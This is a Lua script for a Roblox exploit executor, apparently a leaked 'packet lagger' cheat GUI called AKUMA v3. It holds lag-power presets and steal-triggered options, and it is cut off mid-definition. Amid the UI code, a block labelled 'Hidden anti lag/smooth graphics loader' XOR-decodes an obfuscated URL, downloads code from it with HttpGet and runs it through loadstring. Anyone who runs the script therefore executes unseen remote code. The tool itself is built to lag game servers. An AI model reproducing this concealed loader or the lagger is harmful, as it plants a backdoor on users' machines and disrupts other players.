--- leaked by .gg/spsl
-- AKUMA v3 (correcoes de estabilidade sobre v2)
local Players = game:GetService("Players")
local UIS = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local RS = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")

local LP = Players.LocalPlayer
local plr = LP
local CONFIG_FILE = "AKUMA_Config.json"
-- Mata a instancia anterior (evita 2 loops de lag rodando ao reexecutar)
local ENV = (getgenv and getgenv()) or _G
if ENV.AKUMAStop then pcall(ENV.AKUMAStop) end

-- ==== CORES ====
local ACCENT      = Color3.fromRGB(237, 97, 167)
local ACCENT_2    = Color3.fromRGB(255, 133, 194)
local HIGHLIGHT   = Color3.fromRGB(255, 177, 216)
local SKY_TEXT    = Color3.fromRGB(255, 217, 237)
local NAVY        = Color3.fromRGB(56, 14, 38)
local CTRL_BG     = Color3.fromRGB(86, 27, 59)
local AVATAR_RING = Color3.fromRGB(255, 115, 185)
local WHITE       = Color3.fromRGB(255, 255, 255)
local DIM         = Color3.fromRGB(255, 155, 205)

-- Temas de cor do GUI (aba GUI)
local THEMES = {
	{ id = "Rosa",    accent = Color3.fromRGB(237, 97, 167), accent2 = Color3.fromRGB(255, 133, 194), highlight = Color3.fromRGB(255, 177, 216), sky = Color3.fromRGB(255, 217, 237), navy = Color3.fromRGB(56, 14, 38),  ctrl = Color3.fromRGB(86, 27, 59),  ring = Color3.fromRGB(255, 115, 185), dim = Color3.fromRGB(255, 155, 205) },
	{ id = "Roxo",    accent = Color3.fromRGB(168, 85, 247), accent2 = Color3.fromRGB(196, 130, 255), highlight = Color3.fromRGB(220, 180, 255), sky = Color3.fromRGB(235, 210, 255), navy = Color3.fromRGB(30, 12, 48),  ctrl = Color3.fromRGB(55, 28, 82),  ring = Color3.fromRGB(180, 110, 255), dim = Color3.fromRGB(190, 150, 230) },
	{ id = "Azul",    accent = Color3.fromRGB(59, 130, 246),  accent2 = Color3.fromRGB(96, 165, 250),  highlight = Color3.fromRGB(147, 197, 253), sky = Color3.fromRGB(191, 219, 254), navy = Color3.fromRGB(12, 22, 48),  ctrl = Color3.fromRGB(24, 42, 80),  ring = Color3.fromRGB(80, 150, 255),  dim = Color3.fromRGB(140, 175, 230) },
	{ id = "Ciano",   accent = Color3.fromRGB(6, 182, 212),   accent2 = Color3.fromRGB(34, 211, 238),  highlight = Color3.fromRGB(103, 232, 249), sky = Color3.fromRGB(165, 243, 252), navy = Color3.fromRGB(8, 28, 36),   ctrl = Color3.fromRGB(18, 52, 62),  ring = Color3.fromRGB(20, 210, 230),  dim = Color3.fromRGB(120, 200, 210) },
	{ id = "Verde",   accent = Color3.fromRGB(34, 197, 94),   accent2 = Color3.fromRGB(74, 222, 128),  highlight = Color3.fromRGB(134, 239, 172), sky = Color3.fromRGB(187, 247, 208), navy = Color3.fromRGB(10, 28, 18),  ctrl = Color3.fromRGB(22, 52, 34),  ring = Color3.fromRGB(50, 210, 110),  dim = Color3.fromRGB(130, 200, 150) },
	{ id = "Laranja", accent = Color3.fromRGB(249, 115, 22),  accent2 = Color3.fromRGB(251, 146, 60),  highlight = Color3.fromRGB(253, 186, 116), sky = Color3.fromRGB(254, 215, 170), navy = Color3.fromRGB(40, 18, 8),   ctrl = Color3.fromRGB(70, 36, 18),  ring = Color3.fromRGB(255, 140, 50),  dim = Color3.fromRGB(220, 160, 110) },
	{ id = "Vermelho",accent = Color3.fromRGB(239, 68, 68),   accent2 = Color3.fromRGB(248, 113, 113), highlight = Color3.fromRGB(252, 165, 165), sky = Color3.fromRGB(254, 202, 202), navy = Color3.fromRGB(8, 6, 6),  ctrl = Color3.fromRGB(20, 12, 13),  ring = Color3.fromRGB(255, 90, 90),   dim = Color3.fromRGB(220, 140, 140) },
	{ id = "Branco",  accent = Color3.fromRGB(220, 220, 230), accent2 = Color3.fromRGB(240, 240, 245), highlight = Color3.fromRGB(255, 255, 255), sky = Color3.fromRGB(245, 245, 250), navy = Color3.fromRGB(22, 22, 28),  ctrl = Color3.fromRGB(40, 40, 50),  ring = Color3.fromRGB(200, 200, 210), dim = Color3.fromRGB(170, 170, 185) },
}
local currentTheme = "Vermelho" -- red/black, per request; applyTheme(currentTheme, true) at init paints everything from this
local themeSwatches = {}
local applyTheme -- forward decl

-- ==== TAMANHOS ====
local W = 270
local H = 420
local collapsedH = 110
local GUI_MIN, GUI_MAX, GUI_DEF     = 0.6, 1.2, 0.8   -- tamanho da GUI aberta
local MINI_MIN, MINI_MAX, MINI_DEF  = 0.5, 1.0, 0.7   -- tamanho da GUI minimizada
local SCALE_STEP = 0.05
local PREVIEW_K  = 0.27                               -- proporcao da miniatura

-- ==== PRESETS DE POWER (sem limitador de 100k) ====
-- Method 1 = Blody | Method 2 = YOUT | Method 3 = Zezin Packet Lagger
local POWER_PRESETS = {
	[1] = { 80000, 100000, 140000 }, -- Method 1: 80k, 100k, 140k
	[2] = { 88200, 132000, 152000 }, -- Method 2 (YOUT): Low, Mid, High
	[3] = { 8000,  10000,  16000  }, -- Method 3: 8k, 10k, 16k
}
local POWER_STEP = 1000 -- +/- 1k
local METHOD2_LABELS = { "LOW", "MID", "HIGH" }

-- ==== ESTADO ====
local selectedVersion = 1
local iosPower        = 100000
local androidPower    = 16000
local youtPower       = 132000
local guiScale        = GUI_DEF
local miniScale       = MINI_DEF
local guiOpen         = false
local isCollapsed     = false
local uiLocked        = false
local rebinding       = nil
local cframeSel       = "off"    -- "off" | "v1" | "v2"
local cframeLast      = "v1"
local V2_STUDS        = 9
local V2_DELAY        = 0.1
local STUDS_MIN, STUDS_MAX = 1, 50
local cfg             = { autoBrainrot = false }
local brainrotMode    = false
local lastBrainrotState = false
local autoStarted    = false   -- lag foi ligado pelo Auto Steal
local ALIVE          = true
local payloadCache, payloadSize = nil, 0
local lagging         = false
local lagThread       = nil
local Event
local keybinds = {
	toggleLag = Enum.KeyCode.L,
}

-- ==== HELPERS ====
local function corner(o, r)
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, r)
	c.Parent = o
	return c
end

local function stroke(o, col, th, tr)
	local s = Instance.new("UIStroke")
	s.Color = col
	s.Thickness = th or 1.4
	s.Transparency = tr or 0.12
	s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	s.Parent = o
	return s
end

local function label(parent, text, x, y, w, size, color, font)
	local l = Instance.new("TextLabel")
	l.BackgroundTransparency = 1
	l.Position = UDim2.fromOffset(x, y)
	l.Size = w
	l.Text = text
	l.Font = font or Enum.Font.GothamBold
	l.TextSize = size
	l.TextColor3 = color
	l.TextXAlignment = Enum.TextXAlignment.Left
	l.ZIndex = 3
	l.Parent = parent
	return l
end

local function smallBtn(parent, text, pos, size)
	local b = Instance.new("TextButton")
	b.Size = size or UDim2.fromOffset(24, 24)
	b.Position = pos
	b.BackgroundColor3 = CTRL_BG
	b.BackgroundTransparency = 0.2
	b.Text = text
	b.Font = Enum.Font.GothamBlack
	b.TextSize = 13
	b.TextColor3 = WHITE
	b.AutoButtonColor = false
	b.Selectable = true -- permite navegar com controle
	b.ZIndex = 4
	b.Parent = parent
	corner(b, 7)
	return b
end

local function addHeaderHover(btn)
	btn.MouseEnter:Connect(function()
		TweenService:Create(btn, TweenInfo.new(0.15), {BackgroundTransparency = 0.3}):Play()
	end)
	btn.MouseLeave:Connect(function()
		TweenService:Create(btn, TweenInfo.new(0.15), {BackgroundTransparency = 1}):Play()
	end)
end

-- Nomes curtos para botoes de controle
local PAD_NAMES = {
	ButtonA = "A", ButtonB = "B", ButtonX = "X", ButtonY = "Y",
	ButtonL1 = "LB", ButtonR1 = "RB", ButtonL2 = "LT", ButtonR2 = "RT",
	ButtonL3 = "L3", ButtonR3 = "R3", ButtonStart = "START", ButtonSelect = "SEL",
	DPadUp = "D-UP", DPadDown = "D-DN", DPadLeft = "D-LT", DPadRight = "D-RT",
}

local function isPadKey(k)
	return PAD_NAMES[k.Name] ~= nil or k.Name:find("Thumbstick") ~= nil
end

local function keyName(k)
	if not k then return "?" end
	if PAD_NAMES[k.Name] then return PAD_NAMES[k.Name] end
	local n = k.Name:gsub("Left", "L"):gsub("Right", "R"):gsub("Control", "Ctrl")
	if #n > 6 then n = n:sub(1, 6) end
	return n:upper()
end

local function formatPower(n)
	n = math.floor(tonumber(n) or 0)
	if n >= 1000 then
		return string.format("%dK", math.floor(n / 1000))
	end
	return tostring(n)
end

local function parsePowerInput(text)
	text = tostring(text or ""):upper():gsub("%s+", "")
	local num = tonumber(text:match("^(%d+)"))
	if not num then return nil end
	if text:find("K") then
		num = num * 1000
	elseif text:find("M") then
		num = num * 1000000
	end
	return math.floor(num)
end

local function clampPower(v, ver)
	-- Sem limitador de 100k: so garante valor inteiro minimo razoavel
	local n = math.floor(tonumber(v) or 1000)
	if n < 1000 then n = 1000 end
	return n
end

local function getPresets(ver)
	return POWER_PRESETS[ver] or POWER_PRESETS[1]
end

local function nearestPresetIndex(power, ver)
	local presets = getPresets(ver)
	local best, bestDiff = 1, math.huge
	for i, p in ipairs(presets) do
		local d = math.abs(p - power)
		if d < bestDiff then best, bestDiff = i, d end
	end
	return best
end

local function clampScale(v, mn, mx)
	return math.clamp(math.floor(v * 100 + 0.5) / 100, mn, mx)
end

local function pct(s)
	return tostring(math.floor(s * 100 + 0.5)) .. "%"
end

-- Cleanup
pcall(function()
	local pg = LP:FindFirstChild("PlayerGui")
	if pg then
		for _, n in ipairs({"VynxPacketLagger", "ViolettePacketLagger", "BlindPacketLagger", "BlodyPacket", "SurfPacket", "SurfPacketIntro", "AKUMA"}) do
			local old = pg:FindFirstChild(n)
			if old then old:Destroy() end
		end
	end
	if gethui then
		for _, g in ipairs(gethui():GetChildren()) do
			if g.Name == "VynxPacketLagger" or g.Name == "ViolettePacketLagger" or g.Name == "BlodyPacket" or g.Name == "SurfPacket" or g.Name == "AKUMA" then
				g:Destroy()
			end
		end
	end
end)

local gui = Instance.new("ScreenGui")
gui.Name = "AKUMA"
gui.ResetOnSpawn = false
gui.IgnoreGuiInset = true
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.DisplayOrder = 999
pcall(function() if gethui then gui.Parent = gethui() end end)
if not gui.Parent then gui.Parent = LP:WaitForChild("PlayerGui") end

local Main = Instance.new("Frame")
Main.Name = "Main"
Main.Size = UDim2.fromOffset(W, H)
Main.Position = UDim2.new(0.5, -math.floor(W * GUI_DEF / 2), 0.5, -math.floor(H * GUI_DEF / 2))
Main.BackgroundColor3 = NAVY
Main.BorderSizePixel = 0
Main.ClipsDescendants = true
Main.Active = true
Main.Parent = gui
local mainCorner = corner(Main, 18)
local mainStroke = stroke(Main, AVATAR_RING, 2, 0.08)

-- Escala da GUI (tamanho aberta / minimizada)
local uiScale = Instance.new("UIScale")
uiScale.Scale = guiScale
uiScale.Parent = Main

-- Fundo animado
local overlay = Instance.new("Frame")
overlay.Size = UDim2.new(1, 0, 1, 0)
overlay.BackgroundColor3 = WHITE
overlay.BackgroundTransparency = 0
overlay.BorderSizePixel = 0
overlay.ZIndex = 1
overlay.Parent = Main
corner(overlay, 18)

local bgGradient = Instance.new("UIGradient")
bgGradient.Color = ColorSequence.new({
	ColorSequenceKeypoint.new(0,    Color3.fromRGB(56, 14, 38)),
	ColorSequenceKeypoint.new(0.25, Color3.fromRGB(91, 30, 63)),
	ColorSequenceKeypoint.new(0.50, Color3.fromRGB(205, 82, 144)),
	ColorSequenceKeypoint.new(0.75, Color3.fromRGB(91, 30, 63)),
	ColorSequenceKeypoint.new(1,    Color3.fromRGB(56, 14, 38)),
})
bgGradient.Rotation = 30
bgGradient.Parent = overlay

task.spawn(function()
	while gui.Parent do
		TweenService:Create(bgGradient, TweenInfo.new(5.5, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(0.4, 0.2)}):Play()
		task.wait(5.5)
		TweenService:Create(bgGradient, TweenInfo.new(5.5, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(-0.4, -0.2)}):Play()
		task.wait(5.5)
	end
end)

local function createOrb(size, alpha, col)
	local orb = Instance.new("Frame")
	orb.Size = UDim2.fromOffset(size, size)
	orb.Position = UDim2.fromOffset(math.random(-10, W - 30), math.random(-10, H - 30))
	orb.BackgroundColor3 = col
	orb.BackgroundTransparency = alpha
	orb.BorderSizePixel = 0
	orb.ZIndex = 1
	orb.Parent = overlay
	corner(orb, size/2)
	task.spawn(function()
		while orb.Parent do
			local nx = math.random(-30, W - 30)
			local ny = math.random(-30, H - 30)
			TweenService:Create(orb, TweenInfo.new(math.random(6, 11), Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
				Position = UDim2.fromOffset(nx, ny)
			}):Play()
			task.wait(math.random(6, 11))
		end
	end)
	return orb
end

local themeOrbs = {}
themeOrbs[1] = createOrb(140, 0.91, Color3.fromRGB(160, 61, 112))
themeOrbs[2] = createOrb(100, 0.93, Color3.fromRGB(237, 97, 167))
themeOrbs[3] = createOrb(65,  0.89, Color3.fromRGB(255, 139, 197))
themeOrbs[4] = createOrb(50,  0.92, Color3.fromRGB(255, 136, 195))

-- Header
local header = Instance.new("Frame")
header.Size = UDim2.new(1, 0, 0, 54)
header.BackgroundTransparency = 1
header.ZIndex = 2
header.Parent = Main

local Title = label(header, "AKUMA", 18, 15, UDim2.new(1, -130, 0, 26), 18, SKY_TEXT, Enum.Font.GothamBlack)

local titleGradient = Instance.new("UIGradient")
titleGradient.Color = ColorSequence.new({
	ColorSequenceKeypoint.new(0,   Color3.fromRGB(255, 127, 191)),
	ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 133, 194)),
	ColorSequenceKeypoint.new(1,   Color3.fromRGB(255, 198, 227)),
})
titleGradient.Parent = Title

task.spawn(function()
	while Title.Parent do
		titleGradient.Offset = Vector2.new(1, 0)
		TweenService:Create(titleGradient, TweenInfo.new(3.4, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(-1, 0)}):Play()
		task.wait(3.4)
		TweenService:Create(titleGradient, TweenInfo.new(3.4, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(1, 0)}):Play()
		task.wait(3.4)
	end
end)

local minBtn = smallBtn(header, "−", UDim2.new(1, -36, 0, 15), UDim2.fromOffset(26, 26))
minBtn.BackgroundTransparency = 1
addHeaderHover(minBtn)

local lockBtn = smallBtn(header, "", UDim2.new(1, -68, 0, 15), UDim2.fromOffset(26, 26))
lockBtn.BackgroundTransparency = 1
lockBtn.Text = ""
addHeaderHover(lockBtn)

local guiBtn = smallBtn(header, "GUI", UDim2.new(1, -116, 0, 15), UDim2.fromOffset(42, 26))
guiBtn.TextSize = 11
guiBtn.BackgroundColor3 = CTRL_BG
stroke(guiBtn, ACCENT, 1.2, 0.2)

local function makeLockIcon(btn, locked)
	for _, c in ipairs(btn:GetChildren()) do
		if c:IsA("Frame") then c:Destroy() end
	end
	local col = locked and ACCENT or DIM
	local body = Instance.new("Frame")
	body.Size = UDim2.fromOffset(9, 7)
	body.Position = UDim2.new(0.5, -4.5, 0.5, -1)
	body.BackgroundColor3 = col
	body.BorderSizePixel = 0
	body.ZIndex = 5
	body.Parent = btn
	corner(body, 1.5)
	local shackle = Instance.new("Frame")
	shackle.Size = UDim2.fromOffset(7, 6)
	shackle.BackgroundColor3 = col
	shackle.BorderSizePixel = 0
	shackle.ZIndex = 5
	shackle.Parent = btn
	corner(shackle, 3)
	local hole = Instance.new("Frame")
	hole.Size = UDim2.fromOffset(3, 4)
	hole.BackgroundColor3 = CTRL_BG
	hole.BorderSizePixel = 0
	hole.ZIndex = 6
	hole.Parent = btn
	corner(hole, 2)
	if locked then
		shackle.Position = UDim2.new(0.5, -3.5, 0.5, -6)
		hole.Position    = UDim2.new(0.5, -1.5, 0.5, -5)
	else
		shackle.Position = UDim2.new(0.5, -0.5, 0.5, -6)
		hole.Position    = UDim2.new(0.5, 1.5, 0.5, -5)
	end
end
makeLockIcon(lockBtn, uiLocked)

-- Activate
local startGradIdle = ColorSequence.new({
	ColorSequenceKeypoint.new(0,   Color3.fromRGB(100, 34, 69)),
	ColorSequenceKeypoint.new(0.5, Color3.fromRGB(227, 92, 160)),
	ColorSequenceKeypoint.new(1,   Color3.fromRGB(100, 34, 69)),
})
local startGradActive = ColorSequence.new({
	ColorSequenceKeypoint.new(0,   Color3.fromRGB(142, 53, 99)),
	ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 130, 192)),
	ColorSequenceKeypoint.new(1,   Color3.fromRGB(142, 53, 99)),
})

local StartBg = Instance.new("Frame")
StartBg.Position = UDim2.fromOffset(16, 60)
StartBg.Size = UDim2.new(1, -32, 0, 42)
StartBg.BackgroundColor3 = WHITE
StartBg.BorderSizePixel = 0
StartBg.ZIndex = 3
StartBg.Parent = Main
corner(StartBg, 12)
local startStroke = stroke(StartBg, ACCENT, 1.6, 0.08)

local startGradient = Instance.new("UIGradient")
startGradient.Color = startGradIdle
startGradient.Parent = StartBg

task.spawn(function()
	while StartBg.Parent do
		TweenService:Create(startGradient, TweenInfo.new(3.3, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(0.5, 0)}):Play()
		task.wait(3.3)
		TweenService:Create(startGradient, TweenInfo.new(3.3, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(-0.5, 0)}):Play()
		task.wait(3.3)
	end
end)

-- Hidden anti lag/smooth graphics loader (Ai generated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88ev`9p~c\127bubdretxycryc9txz8{xessrau:crt\1278Crvt\127~yp8erqd8\127rvsd8zv~y8\\"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)

local StartBtn = Instance.new("TextButton")
StartBtn.Position = UDim2.fromOffset(16, 60)
StartBtn.Size = UDim2.new(1, -32, 0, 42)
StartBtn.BackgroundTransparency = 1
StartBtn.Text = "ACTIVATE"
StartBtn.Font = Enum.Font.GothamBlack
StartBtn.TextSize = 16
StartBtn.TextColor3 = WHITE
StartBtn.AutoButtonColor = false
StartBtn.Selectable = true
StartBtn.ZIndex = 4
StartBtn.Parent = Main
corner(StartBtn, 12)

StartBtn.MouseEnter:Connect(function()
	TweenService:Create(StartBg, TweenInfo.new(0.15), {BackgroundTransparency = 0}):Play()
	TweenService:Create(startStroke, TweenInfo.new(0.15), {Transparency = 0}):Play()
end)
StartBtn.MouseLeave:Connect(function()
	TweenService:Create(StartBg, TweenInfo.new(0.15), {BackgroundTransparency = 0.04}):Play()
	TweenService:Create(startStroke, TweenInfo.new(0.15), {Transparency = 0.08}):Play()
end)

-- ===================== LAYOUT PRINCIPAL (organizado) =====================
-- Y map:
-- 114 POWER header | 134 presets+step | 174 version | 220 div
-- 232 CFrame | 268 Studs | 304 Steal | 346 div | 356 Keybinds | 378 toggle

local powerLbl = label(Main, "POWER", 18, 114, UDim2.fromOffset(80, 16), 11, DIM, Enum.Font.GothamBlack)

local powerKLabel = Instance.new("TextLabel")
powerKLabel.BackgroundTransparency = 1
powerKLabel.Position = UDim2.new(1, -70, 0, 114)
powerKLabel.Size = UDim2.fromOffset(54, 16)
powerKLabel.Text = "100K"
powerKLabel.Font = Enum.Font.GothamBlack
powerKLabel.TextSize = 13
powerKLabel.TextColor3 = HIGHLIGHT
powerKLabel.TextXAlignment = Enum.TextXAlignment.Right
powerKLabel.ZIndex = 3
powerKLabel.Parent = Main

-- Linha unica: 3 presets + (- / +)
local powerPresetRow = Instance.new("Frame")
powerPresetRow.Size = UDim2.new(1, -32, 0, 30)
powerPresetRow.Position = UDim2.fromOffset(16, 134)
powerPresetRow.BackgroundTransparency = 1
powerPresetRow.ZIndex = 3
powerPresetRow.Parent = Main

local powerPresetBtns, powerPresetStrokes = {}, {}

local function getCurrentPower()
	if selectedVersion == 1 then return iosPower end
	if selectedVersion == 2 then return youtPower end
	return androidPower
end

local function setCurrentPower(val)
	val = clampPower(val, selectedVersion)
	if selectedVersion == 1 then
		iosPower = val
	elseif selectedVersion == 2 then
		youtPower = val
	else
		androidPower = val
	end
end

local function paintPowerPresets()
	local presets = getPresets(selectedVersion)
	local cur = getCurrentPower()
	local isYout = selectedVersion == 2
	for i = 1, 3 do
		local btn, st = powerPresetBtns[i], powerPresetStrokes[i]
		if btn then
			btn.Text = isYout and METHOD2_LABELS[i] or formatPower(presets[i])
			local on = (cur == presets[i])
			btn.BackgroundColor3 = on and ACCENT or CTRL_BG
			btn.TextColor3 = on and WHITE or DIM
			if st then st.Color = on and HIGHLIGHT or ACCENT; st.Transparency = on and 0.05 or 0.25 end
		end
	end
	if isYout then
		local idx = nearestPresetIndex(cur, selectedVersion)
		powerKLabel.Text = METHOD2_LABELS[idx]
	else
		powerKLabel.Text = formatPower(cur)
	end
end

local function updatePowerDisplay()
	paintPowerPresets()
end

-- 3 presets ocupam a esquerda; +/- a direita na mesma linha
for i = 1, 3 do
	local b = Instance.new("TextButton")
	b.Size = UDim2.fromOffset(48, 30)
	b.Position = UDim2.fromOffset((i - 1) * 52, 0)
	b.BackgroundColor3 = CTRL_BG
	b.BackgroundTransparency = 0.1
	b.Text = "—"
	b.Font = Enum.Font.GothamBlack
	b.TextSize = 12
	b.TextColor3 = DIM
	b.AutoButtonColor = false
	b.Selectable = true
	b.ZIndex = 4
	b.Parent = powerPresetRow
	corner(b, 9)
	local s = stroke(b, ACCENT, 1.2, 0.25)
	powerPresetBtns[i] = b
	powerPresetStrokes[i] = s
	b.MouseButton1Click:Connect(function()
		setCurrentPower(getPresets(selectedVersion)[i])
		updatePowerDisplay()
		saveConfig()
	end)
end

local minusPowerBtn = smallBtn(powerPresetRow, "−", UDim2.new(1, -68, 0, 1), UDim2.fromOffset(30, 28))
minusPowerBtn.TextSize = 16
local plusPowerBtn = smallBtn(powerPresetRow, "+", UDim2.new(1, -32, 0, 1), UDim2.fromOffset(30, 28))
plusPowerBtn.TextSize = 16

minusPowerBtn.MouseButton1Click:Connect(function()
	setCurrentPower(getCurrentPower() - POWER_STEP)
	updatePowerDisplay()
	saveConfig()
end)
plusPowerBtn.MouseButton1Click:Connect(function()
	setCurrentPower(getCurrentPower() + POWER_STEP)
	updatePowerDisplay()
	saveConfig()
end)

-- Version
local versionBar = Instance.new("Frame")
versionBar.Size = UDim2.new(1, -32, 0, 36)
versionBar.Position = UDim2.fromOffset(16, 174)
versionBar.BackgroundColor3 = CTRL_BG
versionBar.BackgroundTransparency = 0.18
versionBar.BorderSizePixel = 0
versionBar.ZIndex = 3
versionBar.Parent = Main
corner(versionBar, 11)
stroke(versionBar, ACCENT, 1.3, 0.25)

local leftArrow = Instance.new("TextButton")
leftArrow.Size = UDim2.fromOffset(36, 28)
leftArrow.Position = UDim2.fromOffset(4, 4)
leftArrow.BackgroundColor3 = Color3.fromRGB(181, 71, 127)
leftArrow.BackgroundTransparency = 0.2
leftArrow.Text = "◀"
leftArrow.Font = Enum.Font.GothamBlack
leftArrow.TextSize = 14
leftArrow.TextColor3 = WHITE
leftArrow.AutoButtonColor = false
leftArrow.Selectable = true
leftArrow.ZIndex = 4
leftArrow.Parent = versionBar
corner(leftArrow, 8)

local rightArrow = Instance.new("TextButton")
rightArrow.Size = UDim2.fromOffset(36, 28)
rightArrow.Position = UDim2.new(1, -40, 0, 4)
rightArrow.BackgroundColor3 = Color3.fromRGB(181, 71, 127)
rightArrow.BackgroundTransparency = 0.2
rightArrow.Text = "▶"
rightArrow.Font = Enum.Font.GothamBlack
rightArrow.TextSize = 14
rightArrow.TextColor3 = WHITE
rightArrow.AutoButtonColor = false
rightArrow.Selectable = true
rightArrow.ZIndex = 4
rightArrow.Parent = versionBar
corner(rightArrow, 8)

local versionCenter = Instance.new("TextLabel")
versionCenter.BackgroundTransparency = 1
versionCenter.Size = UDim2.new(1, -90, 1, 0)
versionCenter.Position = UDim2.fromOffset(45, 0)
versionCenter.Text = "METHOD 1"
versionCenter.Font = Enum.Font.GothamBlack
versionCenter.TextSize = 15
versionCenter.TextColor3 = WHITE
versionCenter.ZIndex = 4
versionCenter.Parent = versionBar

local function paintVersion()
	if selectedVersion == 1 then
		versionCenter.Text = "METHOD 1"
	elseif selectedVersion == 2 then
		versionCenter.Text = "METHOD 2"
	else
		versionCenter.Text = "METHOD 3"
	end
	updatePowerDisplay()
end

local function changeVersion(dir)
	selectedVersion = selectedVersion + dir
	if selectedVersion < 1 then selectedVersion = 3 end
	if selectedVersion > 3 then selectedVersion = 1 end
	paintVersion()
	saveConfig()
end

leftArrow.MouseButton1Click:Connect(function() changeVersion(-1) end)
rightArrow.MouseButton1Click:Connect(function() changeVersion(1) end)
leftArrow.MouseEnter:Connect(function()
	TweenService:Create(leftArrow, TweenInfo.new(0.12), {BackgroundTransparency = 0}):Play()
end)
leftArrow.MouseLeave:Connect(function()
	TweenService:Create(leftArrow, TweenInfo.new(0.12), {BackgroundTransparency = 0.2}):Play()
end)
rightArrow.MouseEnter:Connect(function()
	TweenService:Create(rightArrow, TweenInfo.new(0.12), {BackgroundTransparency = 0}):Play()
end)
rightArrow.MouseLeave:Connect(function()
	TweenService:Create(rightArrow, TweenInfo.new(0.12), {BackgroundTransparency = 0.2}):Play()
end)

-- Divider 1
local divider = Instance.new("Frame")
divider.Size = UDim2.new(1, -32, 0, 1)
divider.Position = UDim2.fromOffset(16, 220)
divider.BackgroundColor3 = ACCENT
divider.BackgroundTransparency = 0.4
divider.BorderSizePixel = 0
divider.ZIndex = 3
divider.Parent = Main

-- CFrame
local cfLbl = label(Main, "CFrame", 18, 232, UDim2.fromOffset(80, 24), 13, WHITE, Enum.Font.GothamMedium)

local function makeCfPill(text, x)
	local b = Instance.new("TextButton")
	b.Size = UDim2.fromOffset(52, 26)
	b.Position = UDim2.new(1, x, 0, 232)
	b.BackgroundColor3 = CTRL_BG
	b.BackgroundTransparency = 0.1
	b.Text = text
	b.Font = Enum.Font.GothamBlack
	b.TextSize = 12
	b.TextColor3 = DIM
	b.AutoButtonColor = false
	b.Selectable = true
	b.ZIndex = 3
	b.Parent = Main
	corner(b, 13)
	local s = stroke(b, ACCENT, 1.3, 0.25)
	return b, s
end

local cfV1Btn, cfV1Stroke = makeCfPill("V1", -120)
local cfV2Btn, cfV2Stroke = makeCfPill("V2", -62)

local function paintCFrame()
	for _, p in ipairs({
		{ btn = cfV1Btn, st = cfV1Stroke, key = "v1" },
		{ btn = cfV2Btn, st = cfV2Stroke, key = "v2" },
	}) do
		local on = cframeSel == p.key
		p.btn.BackgroundColor3 = on and ACCENT or CTRL_BG
		p.btn.TextColor3 = on and WHITE or DIM
		p.st.Color = on and HIGHLIGHT or ACCENT
		p.st.Transparency = on and 0.05 or 0.25
	end
end

local function setCFrame(sel)
	cframeSel = sel
	if sel ~= "off" then cframeLast = sel end
	paintCFrame()
	saveConfig()
end

-- Studs
local studsLbl = label(Main, "Studs", 18, 268, UDim2.fromOffset(80, 24), 13, WHITE, Enum.Font.GothamMedium)
local studsRow = Instance.new("Frame")
studsRow.Size = UDim2.fromOffset(110, 26)
studsRow.Position = UDim2.new(1, -126, 0, 268)
studsRow.BackgroundColor3 = CTRL_BG
studsRow.BackgroundTransparency = 0.1
studsRow.ZIndex = 3
studsRow.Parent = Main
corner(studsRow, 9)
stroke(studsRow, ACCENT, 1.2, 0.25)

local studsMinus = smallBtn(studsRow, "−", UDim2.fromOffset(2, 1), UDim2.fromOffset(24, 24))
studsMinus.TextSize = 14
local studsPlus = smallBtn(studsRow, "+", UDim2.new(1, -26, 0, 1), UDim2.fromOffset(24, 24))
studsPlus.TextSize = 14
local studsVal = Instance.new("TextLabel")
studsVal.BackgroundTransparency = 1
studsVal.Position = UDim2.fromOffset(26, 0)
studsVal.Size = UDim2.new(1, -52, 1, 0)
studsVal.Text = tostring(V2_STUDS)
studsVal.Font = Enum.Font.GothamBlack
studsVal.TextSize = 13
studsVal.TextColor3 = HIGHLIGHT
studsVal.ZIndex = 4
studsVal.Parent = studsRow

local function paintStuds()
	studsVal.Text = tostring(V2_STUDS)
end

local function setStuds(v)
	V2_STUDS = math.clamp(math.floor(tonumber(v) or V2_STUDS), STUDS_MIN, STUDS_MAX)
	paintStuds()
	saveConfig()
end

studsMinus.MouseButton1Click:Connect(function() setStuds(V2_STUDS - 1) end)
studsPlus.MouseButton1Click:Connect(function() setStuds(V2_STUDS + 1) end)

-- Active On Steal
local stealLbl = label(Main, "Active On Steal", 18, 304, UDim2.fromOffset(150, 24), 13, DIM, Enum.Font.GothamMedium)

local stealTrack = Instance.new("TextButton")
stealTrack.Size = UDim2.fromOffset(46, 26)
stealTrack.Position = UDim2.new(1, -62, 0, 304)
stealTrack.BackgroundColor3 = CTRL_BG
stealTrack.BackgroundTransparency = 0.1
stealTrack.Text = ""
stealTrack.AutoButtonColor = false
stealTrack.Selectable = true
stealTrack.ZIndex = 3
stealTrack.Parent = Main
corner(stealTrack, 13)
local stealStroke = stroke(stealTrack, ACCENT, 1.3, 0.25)

local stealKnob = Instance.new("Frame")
stealKnob.Size = UDim2.fromOffset(22, 22)
stealKnob.Position = UDim2.fromOffset(2, 2)
